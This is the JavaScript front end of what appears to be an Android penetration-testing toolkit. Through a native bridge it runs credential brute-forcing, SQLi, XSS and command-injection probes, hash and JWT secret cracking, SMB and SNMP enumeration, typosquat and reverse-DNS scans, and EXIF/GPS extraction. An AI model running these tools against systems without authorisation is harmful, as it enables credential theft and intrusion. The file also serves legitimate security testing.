  if (d.records.length) html += `<div class="card"><h4>Registros (${d.records.length})</h4><pre class="raw">${escapeHtml(d.records.slice(0, 200).join("\n"))}</pre></div>`;
  out.innerHTML = html;
}

// --- CeWL (aba Crawler) ---
async function runCewl() {
  const out = document.getElementById("crawl-out"); const url = document.getElementById("crawl-url").value.trim();
  if (!url) return error(out, "Informe a URL.");
  loading(out); const r = await nativeCall("cewl", { url, min: 5 }); if (!r.ok) return error(out, r.error);
  const d = r.data; LAST_WORDLIST = d.words.map(w => w.word);
  let html = `<div class="msg info">${d.unique} palavras únicas. Top ${d.words.length}:</div><pre class="raw">${escapeHtml(d.words.slice(0, 200).map(w => w.word + " (" + w.count + ")").join("\n"))}</pre>`;
  html += `<div class="controls"><button class="run" onclick='copy(LAST_WORDLIST.join("\\n"))'>Copiar palavras</button></div>`;
  out.innerHTML = html;
}

// --- Searchsploit (aba CVE, JS puro: gera links) ---
function runSearchsploit() {
  const out = document.getElementById("cve-out"); const q = document.getElementById("cve-q").value.trim();
  if (!q) return error(out, "Informe um termo (produto/versão).");
  const enc = encodeURIComponent(q);
  const links = {
    "Exploit-DB": "https://www.exploit-db.com/search?q=" + enc,
    "GitHub (PoC)": "https://github.com/search?q=" + enc + "%20exploit&type=repositories",
    "Packet Storm": "https://packetstormsecurity.com/search/?q=" + enc,
    "Vulners": "https://vulners.com/search?query=" + enc,
    "Google (PoC)": "https://www.google.com/search?q=" + encodeURIComponent(q + " exploit poc github"),
  };
  let html = `<div class="msg info">Fontes de exploit para "<b>${escapeHtml(q)}</b>":</div>`;
  for (const [name, url] of Object.entries(links)) html += `<div class="dork-item"><code>${escapeHtml(name)}</code><div class="actions"><a class="mini" href="${url}" target="_blank" rel="noopener">Abrir &#8599;</a></div></div>`;
  out.innerHTML = html;
}

// --- Brute / SQLi / Hash ---
document.getElementById("br-type").addEventListener("change", function () {
  document.getElementById("br-form-row").style.display = this.value === "http-form" ? "flex" : "none";
});
async function runBrute() {
  const out = document.getElementById("br-out");
  const type = document.getElementById("br-type").value;
  const target = document.getElementById("br-target").value.trim();
  const users = document.getElementById("br-users").value.split("\n").map(x => x.trim()).filter(Boolean);
  const passes = document.getElementById("br-pass").value.split("\n").map(x => x.trim()).filter(Boolean);
  if (!target) return error(out, "Informe o alvo.");
  if (!users.length || !passes.length) return error(out, "Informe usuários e senhas.");
  loading(out);
  const params = { type, target, users, passes, stopfirst: true };
  const port = document.getElementById("br-port").value.trim();
  if (port) params.port = parseInt(port, 10);
  if (type === "http-form") { params.body = document.getElementById("br-body").value; params.fail = document.getElementById("br-fail").value; }
  const r = await nativeCall("bruteforce", params);
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  if (d.found.length) {
    addFinding("Brute Force", target, d);
    let html = `<div class="card"><h4 style="color:var(--accent2)">&#10003; Credencial encontrada!</h4>`;
    for (const c of d.found) html += `<div class="kv"><b class="copyable" onclick='copy(${JSON.stringify(c.user + ":" + c.pass)})' style="color:var(--accent2);font-size:16px">${escapeHtml(c.user)} : ${escapeHtml(c.pass)}</b></div>`;
    out.innerHTML = html + `<div class="kv" style="color:var(--muted)">${d.tested} tentativas</div></div>`;
  } else out.innerHTML = `<div class="card"><div class="kv">Nenhuma credencial válida.</div><div class="kv" style="color:var(--muted)">${d.tested} tentativas</div></div>`;
}
async function runSqli() {
  const out = document.getElementById("sq-out"); const url = document.getElementById("sq-url").value.trim();
  if (!url) return error(out, "Informe a URL com parâmetro (?id=1).");
  loading(out); const r = await nativeCall("sqli", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("SQLi", url, d);
  if (!d.findings.length) return out.innerHTML = '<div class="msg info">Nenhum indício de SQLi (error/boolean/time-based).</div>';
  let html = "";
  for (const f of d.findings) html += `<div class="card"><div class="kv"><span class="badge bad">${escapeHtml(f.severity)}</span> <b>${escapeHtml(f.kind)}</b></div><div class="kv" style="color:var(--muted)">${escapeHtml(f.detail)}</div></div>`;
  out.innerHTML = html;
}
async function runHashcrack() {
  const out = document.getElementById("hc-out"); const hash = document.getElementById("hc-hash").value.trim();
  const words = document.getElementById("hc-words").value.split("\n").map(x => x.trim()).filter(Boolean);
  if (!hash) return error(out, "Informe o hash."); if (!words.length) return error(out, "Informe a wordlist.");
  loading(out);
  const r = await nativeCall("hashcrack", { hash, type: document.getElementById("hc-type").value, words });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  if (d.found) {
    addFinding("Hash Crack", hash, { type: d.type, password: d.password });
    out.innerHTML = `<div class="card"><h4 style="color:var(--accent2)">&#10003; Quebrado (${escapeHtml(d.type)})</h4><div class="kv"><b>Senha:</b> <span class="copyable" onclick='copy(${JSON.stringify(d.password)})' style="color:var(--accent2);font-size:16px">${escapeHtml(d.password)}</span></div><div class="kv" style="color:var(--muted)">${d.tested} testadas</div></div>`;
  } else out.innerHTML = `<div class="card"><div class="kv">Não quebrado.</div><div class="kv" style="color:var(--muted)">${escapeHtml(d.type)} · ${d.tested} testadas</div></div>`;
}

// --- Analisador de APK ---
async function runApkList() {
  const out = document.getElementById("apk-out");
  loading(out);
  const r = await nativeCall("apklist", { query: document.getElementById("apk-q").value.trim() });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  let html = `<div class="msg info">${d.count} app(s):</div>`;
  for (const a of d.apps) {
    const did = "apkd_" + a.package.replace(/[^a-z0-9]/gi, "_");
    html += `<div class="card"><div class="kv" style="display:flex;justify-content:space-between;gap:8px;align-items:center">
      <div><b>${escapeHtml(a.label)}</b><br><span style="color:var(--muted);font-size:11px">${escapeHtml(a.package)}</span></div>
      <span class="mini" onclick="apkDetail('${escapeHtml(a.package)}')">Analisar</span></div><div id="${did}"></div></div>`;
  }
  out.innerHTML = html;
}
async function apkDetail(pkg) {
  const box = document.getElementById("apkd_" + pkg.replace(/[^a-z0-9]/gi, "_"));
  if (!box) return;
  box.innerHTML = '<div class="msg info"><span class="spinner"></span>Analisando...</div>';
  const r = await nativeCall("apklist", { package: pkg });
  if (!r.ok) return box.innerHTML = `<div class="msg error">${escapeHtml(r.error)}</div>`;
  const d = r.data; addFinding("APK Analyze", pkg, { permissions: d.permissions.length, exported: d.exported.length, debuggable: d.debuggable });
  let html = `<div class="card" style="margin-top:6px">
    <div class="kv"><b>Versão:</b> ${escapeHtml(d.version)} · SDK ${d.min_sdk}→${d.target_sdk}</div>
    <div class="kv">${d.debuggable ? '<span class="badge bad">DEBUGGABLE</span> ' : ""}${d.allow_backup ? '<span class="badge warn">backup</span> ' : ""}${d.system ? '<span class="badge">sistema</span>' : ""}</div>
    <div class="kv"><b>Permissões (${d.permissions.length}):</b></div>`;
  for (const p of d.permissions.slice(0, 60)) html += `<div class="kv" style="font-size:11px;padding-left:8px">${escapeHtml(p.replace("android.permission.", ""))}</div>`;
  if (d.exported.length) {
    html += `<div class="kv"><b>Componentes exportados (${d.exported.length}):</b></div>`;
    for (const e of d.exported.slice(0, 40)) html += `<div class="kv" style="font-size:11px;padding-left:8px"><span style="color:var(--warn)">${escapeHtml(e.type)}</span> ${escapeHtml(e.name)}</div>`;
  }
  box.innerHTML = html + "</div>";
}

// ============================================================ Pacote Kali 2 (JS)
// Variante de nativeCall para o seletor de arquivo (exiftool).
function nativePick() {
  return new Promise((resolve) => {
    const id = "c" + (++_seq);
    _pending[id] = resolve;
    if (!window.PenNative || !window.PenNative.pickExif) { resolve({ ok: false, error: "Ponte indisponível (abra pelo app)." }); delete _pending[id]; return; }
    try { window.PenNative.pickExif(id); } catch (e) { resolve({ ok: false, error: String(e) }); delete _pending[id]; }
  });
}

// Variante de nativeCall para o seletor de QUALQUER arquivo (strings/binwalk/carve).
function nativePickFile(mode) {
  return new Promise((resolve) => {
    const id = "c" + (++_seq);
    _pending[id] = resolve;
    if (!window.PenNative || !window.PenNative.pickFile) { resolve({ ok: false, error: "Ponte indisponível (abra pelo app)." }); delete _pending[id]; return; }
    try { window.PenNative.pickFile(id, mode); } catch (e) { resolve({ ok: false, error: String(e) }); delete _pending[id]; }
  });
}

// --- SMB Shares (SMBmap-lite) ---
async function runSmbShares() {
  const out = document.getElementById("smb-out");
  const host = document.getElementById("smb-host").value.trim();
  if (!host) return error(out, "Informe host ou IP.");
  loading(out);
  const r = await nativeCall("smbshares", {
    host,
    user: document.getElementById("smb-user").value.trim(),
    pass: document.getElementById("smb-pass").value,
    domain: document.getElementById("smb-domain").value.trim(),
  });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("SMB Shares", d.host, { shares: d.shares.length, anonymous: d.anonymous });
  let html = `<div class="msg info">${escapeHtml(d.host)} — ${d.shares.length} share(s) (sessão ${d.anonymous ? "anônima" : "autenticada"})</div>`;
  for (const s of d.shares) {
    html += `<div class="card"><div class="kv"><span class="badge ${s.accessible ? "bad" : "ok"}">${s.accessible ? "acessível" : "sem acesso"}</span> <b>${escapeHtml(s.name)}</b></div>`;
    if (s.accessible) {
      html += `<div class="kv" style="color:var(--muted)">${s.entry_count} item(ns) no topo</div>`;
      for (const e of (s.entries || []).slice(0, 20)) html += `<div class="kv" style="font-size:11px;padding-left:8px">${escapeHtml(e)}</div>`;
    } else {
      html += `<div class="kv" style="color:var(--muted);font-size:11px">${escapeHtml(s.error || "")}</div>`;
    }
    html += `</div>`;
  }
  out.innerHTML = html;
}

// --- SNMP Walk ---
async function runSnmpWalk() {
  const out = document.getElementById("snmp-out");
  const host = document.getElementById("snmp-host").value.trim();
  if (!host) return error(out, "Informe host ou IP.");
  loading(out);
  const r = await nativeCall("snmpwalk", {
    host,
    community: document.getElementById("snmp-community").value.trim(),
    oid: document.getElementById("snmp-oid").value.trim(),
    version: document.getElementById("snmp-version").value,
  });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("SNMP Walk", d.host, { oid: d.base_oid, count: d.count });
  if (!d.count) return out.innerHTML = '<div class="msg info">Nenhum resultado (community incorreta, SNMP desligado, ou OID sem dados).</div>';
  let html = `<div class="msg info">${escapeHtml(d.host)} — ${d.count} OID(s) a partir de ${escapeHtml(d.base_oid)}</div>`;
  for (const r2 of d.results) html += `<div class="kv copyable" onclick='copy(${JSON.stringify(r2.value)})' style="font-size:11px"><span style="color:var(--muted)">${escapeHtml(r2.oid)}</span> = <code>${escapeHtml(r2.value)}</code></div>`;
  out.innerHTML = html;
}

// --- Análise Binária: strings / binwalk-lite / carving (foremost/scalpel-lite) ---
async function runStrings() {
  const out = document.getElementById("bin-strings-out");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Aguardando seleção de arquivo...</div>';
  const r = await nativePickFile("strings");
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Strings", d.file, { total: d.count, size: d.size });
  if (!d.count) return out.innerHTML = '<div class="msg info">Nenhuma string legível encontrada (mín. 4 caracteres).</div>';
  let html = `<div class="msg info">${escapeHtml(d.file)} — ${d.size.toLocaleString("pt-BR")} bytes · ${d.count} string(s)${d.truncated ? " (lista truncada)" : ""}</div>`;
  for (const s of d.strings) {
    const badTag = s.tag && (s.tag.includes("segredo") || s.tag.includes("chave"));
    const tagBadge = s.tag ? `<span class="badge ${badTag ? "bad" : "warn"}">${escapeHtml(s.tag)}</span> ` : "";
    html += `<div class="kv copyable" onclick='copy(${JSON.stringify(s.text)})' style="font-size:11px"><span style="color:var(--muted)">${s.offset_hex}</span> ${tagBadge}<code>${escapeHtml(s.text)}</code></div>`;
  }
  out.innerHTML = html;
}

async function runBinwalk() {
  const out = document.getElementById("bin-binwalk-out");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Aguardando seleção de arquivo...</div>';
  const r = await nativePickFile("binwalk");
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Binwalk", d.file, { found: d.found, size: d.size });
  if (!d.found) return out.innerHTML = '<div class="msg info">Nenhuma assinatura de arquivo conhecida encontrada.</div>';
  let html = `<div class="msg info">${escapeHtml(d.file)} — ${d.size.toLocaleString("pt-BR")} bytes · ${d.found} assinatura(s)${d.truncated ? " (lista truncada)" : ""}</div>`;
  for (const s of d.signatures) html += `<div class="kv"><span style="color:var(--muted)">${s.offset_hex}</span> <b>${escapeHtml(s.type)}</b></div>`;
  out.innerHTML = html;
}

async function runCarve() {
  const out = document.getElementById("bin-carve-out");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Aguardando seleção de arquivo...</div>';
  const r = await nativePickFile("carve");
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Carving", d.file, { carved: d.carved_count, size: d.size });
  if (!d.carved_count) return out.innerHTML = '<div class="msg info">Nenhum arquivo recuperável encontrado (PNG/JPEG/GIF/ZIP/PDF/chaves PEM).</div>';
  let html = `<div class="msg info">${d.carved_count} arquivo(s) recuperado(s) em:<br><code style="font-size:10px">${escapeHtml(d.dir)}</code></div>`;
  for (const c of d.carved) {
    html += `<div class="card"><div class="kv"><b>${escapeHtml(c.type)}</b> · ${c.size.toLocaleString("pt-BR")} bytes · offset ${c.offset}</div>`;
    if (c.preview_base64) html += `<img src="data:${c.mime};base64,${c.preview_base64}" style="max-width:100%;border-radius:8px;margin-top:6px">`;
    html += `<div class="kv" style="font-size:10px;color:var(--muted)">${escapeHtml(c.path)}</div></div>`;
  }
  out.innerHTML = html;
}

// --- Auditoria do Aparelho (Lynis-lite: hardening do próprio Android) ---
async function runDeviceAudit() {
  const out = document.getElementById("audit-out");
  loading(out);
  const r = await nativeCall("deviceaudit", {});
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Auditoria do Aparelho", d.model, { score: d.score, grade: d.grade });
  const gradeColor = { A: "var(--accent2)", B: "var(--accent2)", C: "var(--warn)", D: "var(--warn)", F: "var(--danger)" }[d.grade] || "var(--muted)";
  let html = `<div class="card"><h4>Nota geral: <span style="color:${gradeColor}">${d.grade}</span> (${d.score}/100)</h4><div class="kv" style="color:var(--muted)">${escapeHtml(d.model)}</div></div>`;
  for (const c of d.checks) {
    html += `<div class="kv"><span class="badge ${c.ok ? "ok" : "bad"}">${c.points}/${c.max_points}</span> <b>${escapeHtml(c.name)}</b><br><span style="font-size:11px;color:var(--muted)">${escapeHtml(c.detail)}</span>`;
    if (c.advice) html += `<br><span style="font-size:11px;color:var(--warn)">&#9888; ${escapeHtml(c.advice)}</span>`;
    html += `</div>`;
  }
  if (d.self_debuggable) html += `<div class="msg warn">&#9888; Este próprio build do PenToolkit está "debuggable" (normal em build debug, mas não deve ir pra produção assim).</div>`;
  out.innerHTML = html;
}

// --- XSS / CmdInjection (aba Brute) ---
async function runXss() {
  const out = document.getElementById("xss-out"); const url = document.getElementById("xss-url").value.trim();
  if (!url) return error(out, "Informe a URL com parâmetro (?q=teste).");
  loading(out); const r = await nativeCall("xsstest", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("XSS", url, d);
  if (!d.findings.length) return out.innerHTML = `<div class="msg info">Sem reflexão de XSS nos parâmetros: ${escapeHtml((d.params || []).join(", "))}.</div>`;
  let html = "";
  for (const f of d.findings) html += `<div class="card"><div class="kv"><span class="badge bad">refletido</span> <b>${escapeHtml(f.param)}</b></div><div class="kv" style="color:var(--muted)"><code>${escapeHtml(f.payload)}</code></div></div>`;
  out.innerHTML = html;
}
async function runCmdinject() {
  const out = document.getElementById("ci-out"); const url = document.getElementById("ci-url").value.trim();
  if (!url) return error(out, "Informe a URL com parâmetro (?host=1).");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Testando payloads time-based...</div>';
  const r = await nativeCall("cmdinject", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("CmdInjection", url, d);
  if (!d.findings.length) return out.innerHTML = `<div class="msg info">Sem command injection time-based (baseline ${d.baseline_ms}ms).</div>`;
  let html = "";
  for (const f of d.findings) html += `<div class="card"><div class="kv"><span class="badge bad">${f.delay_ms}ms</span> <code>${escapeHtml(f.payload)}</code></div></div>`;
  out.innerHTML = html;
}

// --- testssl-lite protocolos (aba Testes Web) ---
async function runTlsversions() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe um host.");
  loading(out); const r = await nativeCall("tlsversions", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("TLS Protocols", d.host, d);
  let html = `<div class="card"><h4>Protocolos — ${escapeHtml(d.host)}</h4>`;
  if (!d.supported.length) html += '<div class="kv" style="color:var(--muted)">nenhum negociável (o Android pode não suportar versões antigas)</div>';
  for (const pr of d.supported) { const w = d.weak.includes(pr); html += `<div class="kv"><span class="badge ${w ? "bad" : "ok"}">${escapeHtml(pr)}</span>${w ? " obsoleto" : ""}</div>`; }
  out.innerHTML = html + "</div>";
}

// --- JWT ---
function b64urlDecode(s) {
  s = s.replace(/-/g, "+").replace(/_/g, "/"); while (s.length % 4) s += "=";
  try { return decodeURIComponent(escape(atob(s))); } catch (e) { return atob(s); }
}
function runJwtDecode() {
  const out = document.getElementById("jwt-out"); const t = document.getElementById("jwt-token").value.trim();
  const parts = t.split("."); if (parts.length !== 3) return error(out, "Token inválido (precisa de 3 partes).");
  let h, p;
  try { h = JSON.parse(b64urlDecode(parts[0])); p = JSON.parse(b64urlDecode(parts[1])); } catch (e) { return error(out, "Falha ao decodificar base64/JSON."); }
  let html = `<div class="card"><h4>Header</h4><pre class="raw">${escapeHtml(JSON.stringify(h, null, 2))}</pre></div>`;
  html += `<div class="card"><h4>Payload</h4><pre class="raw">${escapeHtml(JSON.stringify(p, null, 2))}</pre></div>`;
  if (String(h.alg || "").toLowerCase() === "none") html += `<div class="msg error">alg: none — token pode ser forjado sem assinatura!</div>`;
  if (p.exp) { const d = new Date(p.exp * 1000); const expd = d < new Date(); html += `<div class="kv"><b>exp:</b> ${escapeHtml(d.toLocaleString())} ${expd ? '<span class="badge bad">expirado</span>' : '<span class="badge ok">válido</span>'}</div>`; }
  out.innerHTML = html;
}
async function runJwtCrack() {
  const out = document.getElementById("jwt-out"); const token = document.getElementById("jwt-token").value.trim();
  const words = document.getElementById("jwt-words").value.split("\n").map(x => x.trim()).filter(Boolean);
  if (!token) return error(out, "Cole o token."); if (!words.length) return error(out, "Informe a wordlist p/ o brute.");
  loading(out); const r = await nativeCall("jwtcrack", { token, words }); if (!r.ok) return error(out, r.error);
  const d = r.data; let html = "";
  if (d.none_vuln) html += `<div class="msg error">alg: none — forjável sem assinatura!</div>`;
  if (d.found) {
    addFinding("JWT", token.slice(0, 24) + "...", { alg: d.alg, secret: d.secret });
    html += `<div class="card"><h4 style="color:var(--accent2)">&#10003; Segredo quebrado (${escapeHtml(d.alg)})</h4><div class="kv"><b>Segredo:</b> <span class="copyable" onclick='copy(${JSON.stringify(d.secret)})' style="color:var(--accent2);font-size:16px">${escapeHtml(d.secret)}</span></div><div class="kv" style="color:var(--muted)">${d.tested} testados</div></div>`;
  } else html += `<div class="card"><div class="kv">Segredo não encontrado (alg ${escapeHtml(d.alg)}).</div><div class="kv" style="color:var(--muted)">${d.tested} testados</div></div>`;
  out.innerHTML = html;
}

// --- CyberChef-lite ---
function runEncoder() {
  const out = document.getElementById("enc-out"); const s = document.getElementById("enc-in").value; const op = document.getElementById("enc-op").value;
  let r = "";
  try {
    switch (op) {
      case "b64e": r = btoa(unescape(encodeURIComponent(s))); break;
      case "b64d": r = decodeURIComponent(escape(atob(s))); break;
      case "urle": r = encodeURIComponent(s); break;
      case "urld": r = decodeURIComponent(s); break;
      case "hexe": r = Array.from(s).map(c => c.charCodeAt(0).toString(16).padStart(2, "0")).join(""); break;
      case "hexd": r = (s.replace(/[^0-9a-fA-F]/g, "").match(/.{1,2}/g) || []).map(x => String.fromCharCode(parseInt(x, 16))).join(""); break;
      case "rot13": r = s.replace(/[a-zA-Z]/g, c => { const b = c <= "Z" ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - b + 13) % 26 + b); }); break;
      case "htmle": r = s.replace(/[&<>"']/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])); break;
      case "htmld": { const ta = document.createElement("textarea"); ta.innerHTML = s; r = ta.value; break; }
      case "revs": r = Array.from(s).reverse().join(""); break;
    }
  } catch (e) { return error(out, "Falha: " + e.message); }
  window.__encLast = r;
  out.innerHTML = `<pre class="raw">${escapeHtml(r)}</pre><div class="controls"><button class="run" onclick='copy(window.__encLast)'>Copiar</button></div>`;
}

// --- exiftool / dnstwist / revdns (aba Forense) ---
const IMAGE_SEARCH_ENGINES_BY_URL = [
  ["Google Images", u => `https://www.google.com/searchbyimage?image_url=${encodeURIComponent(u)}&safe=off`],
  ["Yandex", u => `https://yandex.com/images/search?rpt=imageview&url=${encodeURIComponent(u)}`],
  ["Bing Visual Search", u => `https://www.bing.com/images/search?view=detailv2&iss=sbi&q=imgurl:${encodeURIComponent(u)}`],
  ["TinEye", u => `https://tineye.com/search?url=${encodeURIComponent(u)}`],
];
const IMAGE_SEARCH_ENGINES_UPLOAD = [
  ["Google Images", "https://images.google.com/"],
  ["Yandex", "https://yandex.com/images/"],
  ["Bing Visual Search", "https://www.bing.com/visualsearch"],
  ["TinEye", "https://tineye.com/"],
];

async function runExif() {
  const out = document.getElementById("exif-out");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Aguardando seleção de imagem...</div>';
  const r = await nativePick(); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("EXIF", "imagem", { gps: !!d.gps, campos: Object.keys(d.exif || {}).length, sha256: d.sha256 });
  let html = "";
  if (d.gps) html += `<div class="card"><h4 style="color:var(--danger)">&#128205; GPS encontrado</h4><div class="kv"><b>Lat:</b> ${d.gps.lat} &nbsp; <b>Lon:</b> ${d.gps.lon}</div><div class="kv"><a class="mini" href="${d.gps.maps}" target="_blank" rel="noopener">Abrir no Maps &#8599;</a></div></div>`;
  const ex = d.exif || {}; const keys = Object.keys(ex);
  if (keys.length) { html += `<div class="card"><h4>Metadados</h4>`; for (const k of keys) html += `<div class="kv"><b>${escapeHtml(k)}:</b> ${escapeHtml(String(ex[k]))}</div>`; html += "</div>"; }
  if (!d.gps && !keys.length) html += '<div class="msg info">Imagem sem metadados EXIF (provavelmente removidos por app/rede social).</div>';

  html += `<div class="card"><h4>Hashes (locais, pra identificar/comparar depois)</h4>
    ${d.width ? `<div class="kv"><b>Dimensões:</b> ${d.width}×${d.height}</div>` : ""}
    ${d.sha256 ? `<div class="kv copyable" onclick='copy(${JSON.stringify(d.sha256)})'><b>SHA256:</b> ${escapeHtml(d.sha256)}</div>` : ""}
    ${d.dhash ? `<div class="kv copyable" onclick='copy(${JSON.stringify(d.dhash)})'><b>dHash:</b> ${escapeHtml(d.dhash)}</div>` : ""}
  </div>`;

  html += `<div class="card"><h4>Buscar essa foto na web</h4>
    <div class="kv" style="color:var(--muted);font-size:12px">O arquivo está só no aparelho — abra um dos links abaixo e envie a foto manualmente lá (nenhum motor aceita upload por link direto).</div>
    ${IMAGE_SEARCH_ENGINES_UPLOAD.map(([name, url]) => `<div class="kv"><a class="mini" href="${url}" target="_blank" rel="noopener">${escapeHtml(name)} &#8599;</a></div>`).join("")}
  </div>`;
  out.innerHTML = html;
}

function runReverseImageLinks() {
  const out = document.getElementById("revimg-out");
  const url = document.getElementById("revimg-url").value.trim();
  if (!url) return error(out, "Informe a URL da imagem.");
  addFinding("Busca de Imagem Reversa", url, { url });
  let html = `<div class="card"><h4>Links de busca pronta</h4>`;
  for (const [name, build] of IMAGE_SEARCH_ENGINES_BY_URL) {
    html += `<div class="kv"><a class="mini" href="${build(url)}" target="_blank" rel="noopener">${escapeHtml(name)} &#8599;</a></div>`;
  }
  html += `</div>`;
  out.innerHTML = html;
}
async function runDnstwist() {
  const out = document.getElementById("dt-out"); const domain = document.getElementById("dt-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Gerando e resolvendo variações...</div>';
  const r = await nativeCall("dnstwist", { domain }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("dnstwist", domain, { registered: d.registered.length });
  let html = `<div class="card"><div class="kv"><b>${escapeHtml(d.domain)}</b> — ${d.registered.length} de ${d.generated} variações registradas</div></div>`;
  for (const v of d.registered) html += `<div class="kv"><span class="badge warn">${escapeHtml(v.ip)}</span> ${escapeHtml(v.domain)}</div>`;
  if (!d.registered.length) html += '<div class="msg info">Nenhuma variação registrada resolveu.</div>';
  out.innerHTML = html;
}
async function runRevdns() {
  const out = document.getElementById("rv-out"); const range = document.getElementById("rv-range").value.trim();
  if (!range) return error(out, "Informe a faixa (ex.: 192.168.0).");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Varrendo PTR (/24)...</div>';
  const r = await nativeCall("revdns", { range }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("Reverse DNS", d.base, { hosts: d.hosts.length });
  let html = `<div class="card"><div class="kv"><b>${escapeHtml(d.base)}</b> — ${d.hosts.length} host(s) com PTR</div></div>`;
  for (const h of d.hosts) html += `<div class="kv"><b>${escapeHtml(h.ip)}</b> → ${escapeHtml(h.hostname)}</div>`;
  if (!d.hosts.length) html += '<div class="msg info">Nenhum PTR encontrado na faixa.</div>';
  out.innerHTML = html;
}

// ============================================================ Utils (JS puro + hashes nativos)
function b64EncodeUtf8(str) {
  return btoa(unescape(encodeURIComponent(str)));
}
function b64DecodeUtf8(str) {
  let s = str.replace(/\s+/g, "");
  const pad = s.length % 4;
  if (pad) s += "=".repeat(4 - pad);
  return decodeURIComponent(escape(atob(s)));
}
function toHex(str) {
  return Array.from(new TextEncoder().encode(str)).map(b => b.toString(16).padStart(2, "0")).join("");
}
function fromHex(hex) {
  const clean = hex.trim().replace(/\s+/g, "");
  const bytes = new Uint8Array(clean.length / 2);
  for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(clean.substr(i * 2, 2), 16);
  return new TextDecoder().decode(bytes);
}
function htmlEncode(s) { return escapeHtml(s); }
function htmlDecode(s) {
  const el = document.createElement("textarea"); el.innerHTML = s; return el.value;
}

async function runPwpwned() {
  const out = document.getElementById("u-pwned-out");
  const password = document.getElementById("u-pwned-pass").value;
  if (!password) return error(out, "Informe uma senha.");
  loading(out);
  const r = await nativeCall("pwpwned", { password });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Senha Vazada", "(senha oculta)", { breached: d.breached, count: d.count });
  out.innerHTML = d.breached
    ? `<div class="msg warn">&#9888; Essa senha apareceu em <b>${d.count.toLocaleString("pt-BR")}</b> vazamento(s) conhecido(s). Não a use.</div>`
    : '<div class="msg info">&#9989; Essa senha não apareceu em nenhum vazamento conhecido pela Pwned Passwords.</div>';
}

function runEncode(action) {
  const out = document.getElementById("u-enc-out");
  const text = document.getElementById("u-text").value;
  const method = document.getElementById("u-method").value;
  let result;
  try {
    if (action === "encode") {
      result = method === "base64" ? b64EncodeUtf8(text)
        : method === "url" ? encodeURIComponent(text)
        : method === "hex" ? toHex(text)
        : htmlEncode(text);
    } else {
      result = method === "base64" ? b64DecodeUtf8(text)
        : method === "url" ? decodeURIComponent(text)
        : method === "hex" ? fromHex(text)
        : htmlDecode(text);
    }
  } catch (e) { return error(out, "Falha: " + e.message); }
  out.innerHTML = `<pre class="raw copyable" onclick='copy(${JSON.stringify(result)})'>${escapeHtml(result)}</pre>`;
}

async function runHashes() {
  const out = document.getElementById("u-hash-out");
  const text = document.getElementById("u-hash-text").value;
  const r = await nativeCall("hashes", { text });
  if (!r.ok) return error(out, r.error);
  let html = "";
  for (const [k, v] of Object.entries(r.data)) html += `<div class="kv copyable" onclick='copy(${JSON.stringify(v)})'><b>${k}:</b> ${v}</div>`;
  out.innerHTML = `<div class="card">${html}</div>`;
}

const HASH_PATTERNS = [
  [/^[a-f0-9]{32}$/, ["MD5", "NTLM", "MD4"]],
  [/^[a-f0-9]{40}$/, ["SHA-1", "RIPEMD-160"]],
  [/^[a-f0-9]{56}$/, ["SHA-224"]],
  [/^[a-f0-9]{64}$/, ["SHA-256", "SHA3-256"]],
  [/^[a-f0-9]{96}$/, ["SHA-384"]],
  [/^[a-f0-9]{128}$/, ["SHA-512", "SHA3-512"]],
];
function runIdentify() {
  const out = document.getElementById("u-id-out");
  const value = document.getElementById("u-id-hash").value.trim().toLowerCase();
  if (!value) return error(out, "Informe um hash.");
  const cands = [];
  if (/^\$2[aby]\$/.test(value)) cands.push("bcrypt");
  else if (value.startsWith("$1$")) cands.push("MD5 crypt (Unix)");
  else if (value.startsWith("$5$")) cands.push("SHA-256 crypt (Unix)");
  else if (value.startsWith("$6$")) cands.push("SHA-512 crypt (Unix)");
  else if (value.startsWith("$argon2")) cands.push("Argon2");
  for (const [re, names] of HASH_PATTERNS) if (re.test(value)) cands.push(...names);
  const list = cands.length ? cands : ["Formato não reconhecido"];
  out.innerHTML = `<div class="card"><div class="kv"><b>Tamanho:</b> ${value.length}</div>
    <div class="kv"><b>Candidatos:</b> ${list.map(escapeHtml).join(", ")}</div></div>`;
}

function runPassword() {
  const out = document.getElementById("u-pw-out");
  let len = parseInt(document.getElementById("u-pw-len").value) || 16;
  len = Math.max(4, Math.min(len, 128));
  const lower = "abcdefghijklmnopqrstuvwxyz";
  const pools = [lower];
  if (document.getElementById("u-pw-upper").checked) pools.push("ABCDEFGHIJKLMNOPQRSTUVWXYZ");
  if (document.getElementById("u-pw-digits").checked) pools.push("0123456789");
  if (document.getElementById("u-pw-symbols").checked) pools.push("!@#$%^&*()-_=+[]{};:,.?");
  const alphabet = pools.join("");
  const rnd = (n) => { const a = new Uint32Array(1); crypto.getRandomValues(a); return a[0] % n; };
  const chars = pools.map(p => p[rnd(p.length)]);
  while (chars.length < len) chars.push(alphabet[rnd(alphabet.length)]);
